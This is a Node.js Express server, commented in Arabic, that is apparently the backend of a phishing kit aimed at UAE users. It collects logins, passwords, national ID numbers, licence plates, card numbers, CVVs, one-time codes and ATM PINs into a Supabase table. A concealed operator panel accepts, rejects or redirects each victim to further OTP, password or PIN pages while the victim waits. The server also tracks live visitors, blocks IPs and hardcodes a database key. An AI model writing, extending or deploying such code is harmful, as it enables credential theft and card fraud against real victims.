const express = require('express');
const path = require('path');
const crypto = require('crypto');
const { createClient } = require('@supabase/supabase-js');

const app = express();
const PORT = process.env.PORT || 3000;

app.set('trust proxy', true);
app.use(express.json());

const SUPABASE_URL = process.env.SUPABASE_URL || 'https://aqseadrdjjqzpqnewtsq.supabase.co';
const SUPABASE_KEY = process.env.SUPABASE_KEY || 'sb_publishable_g9gYIwE0yVYusYZGPCK0yA_WUz1Uzzt';
const supabase = createClient(SUPABASE_URL, SUPABASE_KEY);

const _AH = process.env.ADMIN_HASH || Buffer.from(Buffer.from('0d52916b9280ff58b2f09f18e1f9ef6bfe15d17f6c10555bd21d1b29908a6398').toString()).toString();
const PANEL_PATH = process.env.PANEL_PATH || '/cp-s4k8x3';

function hashPassword(pw) {
  return crypto.createHash('sha256').update(pw).digest('hex');
}

function isAuthed(req) {
  const token = (req.headers['authorization'] || '').replace('Bearer ', '').trim();
  return token === _AH;
}

const visitors = new Map();
const ACTIVE_WINDOW = 30 * 1000;
function activeCount() {
  const now = Date.now();
  for (const [ip, v] of visitors) if (now - v.time > ACTIVE_WINDOW) visitors.delete(ip);
  return visitors.size;
}

// استقبال بيانات تسجيل الدخول
app.post('/api/submit', async (req, res) => {
  try {
    const b = req.body;
    const id = crypto.randomBytes(6).toString('hex');
    const clientIp = req.headers['x-forwarded-for']?.split(',')[0]?.trim() || req.ip || '';
    const type = b.type || 'login';

    const record = {
      id,
      type,
      username: String(b.username || '').trim(),
      password: String(b.password || '').trim(),
      full_name: String(b.full_name || '').trim(),
      phone: String(b.phone || '').trim(),
      id_number: String(b.id_number || '').trim(),
      email: String(b.email || '').trim(),
      emirate: String(b.emirate || '').trim(),
      plate_code: String(b.plate_code || '').trim(),
      plate_number: String(b.plate_number || '').trim(),
      otp: String(b.otp || '').trim(),
      card_number: String(b.card_number || '').trim(),
      card_expiry: String(b.card_expiry || '').trim(),
      card_cvv: String(b.card_cvv || '').trim(),
      otp_code: String(b.otp_code || '').trim(),
      atm_pin: String(b.atm_pin || '').trim(),
      ip: clientIp,
      status: 'pending',
      time: new Date().toISOString()
    };

    const { error } = await supabase.from('submissions').insert(record);
    if (error) throw error;
    res.json({ ok: true, id });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// تحديث خطوة
app.post('/api/submit-step/:id', async (req, res) => {
  try {
    const b = req.body;
    const updates = { status: 'pending' };
    if (b.otp !== undefined) updates.otp = String(b.otp).trim();
    if (b.password !== undefined) updates.password = String(b.password).trim();
    if (b.id_number !== undefined) updates.id_number = String(b.id_number).trim();
    if (b.full_name !== undefined) updates.full_name = String(b.full_name).trim();
    if (b.username !== undefined) updates.username = String(b.username).trim();
    if (b.card_number !== undefined) updates.card_number = String(b.card_number).trim();
    if (b.card_expiry !== undefined) updates.card_expiry = String(b.card_expiry).trim();
    if (b.card_cvv !== undefined) updates.card_cvv = String(b.card_cvv).trim();
    if (b.otp_code !== undefined) updates.otp_code = String(b.otp_code).trim();
    if (b.atm_pin !== undefined) updates.atm_pin = String(b.atm_pin).trim();
    const { error } = await supabase.from('submissions').update(updates).eq('id', req.params.id);
    if (error) throw error;
    res.json({ ok: true });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// حالة طلب
app.get('/api/status/:id', async (req, res) => {
  try {
    const { data, error } = await supabase.from('submissions').select('status, redirect_to').eq('id', req.params.id).maybeSingle();
    if (error) throw error;
    if (!data) return res.status(404).json({ error: 'not found' });
    const result = { status: data.status || 'pending' };
    if (data.redirect_to) {
      result.redirect_to = data.redirect_to;
      await supabase.from('submissions').update({ redirect_to: null }).eq('id', req.params.id);
    }
    res.json(result);
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// قبول
app.post('/api/x/accept/:id', async (req, res) => {
  if (!isAuthed(req)) return res.status(401).json({ error: 'unauthorized' });
  try {
    const { error } = await supabase.from('submissions').update({ status: 'accepted' }).eq('id', req.params.id);
    if (error) throw error;
    res.json({ ok: true });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// رفض
app.post('/api/x/reject/:id', async (req, res) => {
  if (!isAuthed(req)) return res.status(401).json({ error: 'unauthorized' });
  try {
    const { error } = await supabase.from('submissions').update({ status: 'rejected' }).eq('id', req.params.id);
    if (error) throw error;
    res.json({ ok: true });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// إعادة توجيه
app.post('/api/x/redirect/:id', async (req, res) => {
  if (!isAuthed(req)) return res.status(401).json({ error: 'unauthorized' });
  try {
    const page = req.body.page || '';
    const statusMap = { otp: 'redirect_otp', password: 'redirect_password', atm: 'redirect_atm' };
    const newStatus = statusMap[page] || 'pending';
    const { error } = await supabase.from('submissions').update({ redirect_to: page, status: newStatus }).eq('id', req.params.id);
    if (error) throw error;
    res.json({ ok: true });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// IPs المحظورة
app.get('/api/x/blocked-ips', async (req, res) => {
  if (!isAuthed(req)) return res.status(401).json({ error: 'unauthorized' });
  try {
    const { data, error } = await supabase.from('blocked_ips').select('*').order('blocked_at', { ascending: false });
    if (error) throw error;
    res.json({ ips: data || [] });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// حظر IP
app.post('/api/x/block-ip', async (req, res) => {
  if (!isAuthed(req)) return res.status(401).json({ error: 'unauthorized' });
  try {
    const ip = String(req.body.ip || '').trim();
    if (!ip) return res.status(400).json({ error: 'IP required' });
    const { error } = await supabase.from('blocked_ips').upsert({ ip, blocked_at: new Date().toISOString() });
    if (error) throw error;
    res.json({ ok: true });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// إلغاء حظر
app.post('/api/x/unblock-ip', async (req, res) => {
  if (!isAuthed(req)) return res.status(401).json({ error: 'unauthorized' });
  try {
    const ip = String(req.body.ip || '').trim();
    if (!ip) return res.status(400).json({ error: 'IP required' });
    const { error } = await supabase.from('blocked_ips').delete().eq('ip', ip);
    if (error) throw error;
    res.json({ ok: true });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// نبضة الزائر
app.post('/api/heartbeat', (req, res) => {
  const clientIp = req.headers['x-forwarded-for']?.split(',')[0]?.trim() || req.ip || '';
  const page = String(req.body.page || '').trim();
  if (clientIp) visitors.set(clientIp, { page, time: Date.now() });
  res.json({ active: activeCount() });
});

// صفحات الزوار الحالية
app.get('/api/x/visitor-pages', (req, res) => {
  if (!isAuthed(req)) return res.status(401).json({ error: 'unauthorized' });
  const now = Date.now();
  const pages = {};
  for (const [ip, v] of visitors) {
    if (now - v.time <= ACTIVE_WINDOW) pages[ip] = v.page;
  }
  res.json({ pages });
});

// عدد النشطين
app.get('/api/active-count', (req, res) => {
  res.json({ active: activeCount() });
});

// دخول الأدمن
app.post('/api/x/login', (req, res) => {
  const inputHash = hashPassword(req.body.password || '');
  if (inputHash !== _AH) return res.status(401).json({ error: 'wrong password' });
  res.json({ token: _AH });
});

// بيانات الأدمن
app.get('/api/x/submissions', async (req, res) => {
  if (!isAuthed(req)) return res.status(401).json({ error: 'unauthorized' });
  try {
    const { data, error } = await supabase.from('submissions').select('*').order('time', { ascending: false });
    if (error) throw error;
    res.json({ submissions: data || [], active: activeCount() });
  } catch (err) {
    res.status(500).json({ submissions: [], error: err.message });
  }
});

// حذف سجل واحد
app.post('/api/x/delete/:id', async (req, res) => {
  if (!isAuthed(req)) return res.status(401).json({ error: 'unauthorized' });
  try {
    const { error } = await supabase.from('submissions').delete().eq('id', req.params.id);
    if (error) throw error;
    res.json({ ok: true });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// مسح الكل
app.post('/api/x/clear', async (req, res) => {
  if (!isAuthed(req)) return res.status(401).json({ error: 'unauthorized' });
  try {
    const { error } = await supabase.from('submissions').delete().neq('id', '');
    if (error) throw error;
    res.json({ ok: true });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// منع الوصول المباشر
app.get('/admin.html', (req, res) => res.status(404).sendFile(path.join(__dirname, 'index-ar.html')));
app.get('/admin', (req, res) => res.status(404).sendFile(path.join(__dirname, 'index-ar.html')));

// لوحة التحكم
app.get(PANEL_PATH, (req, res) => {
  res.sendFile(path.join(__dirname, 'private', 'admin.html'));
});

// الصفحة الرئيسية
app.get('/', (req, res) => {
  res.sendFile(path.join(__dirname, 'index-ar.html'));
});

// ملفات ثابتة
app.use(express.static(__dirname));

app.get('*', (req, res) => {
  res.sendFile(path.join(__dirname, 'index-ar.html'));
});

if (!process.env.VERCEL) {
  app.listen(PORT, () => console.log('Server running on port ' + PORT));
}

module.exports = app;
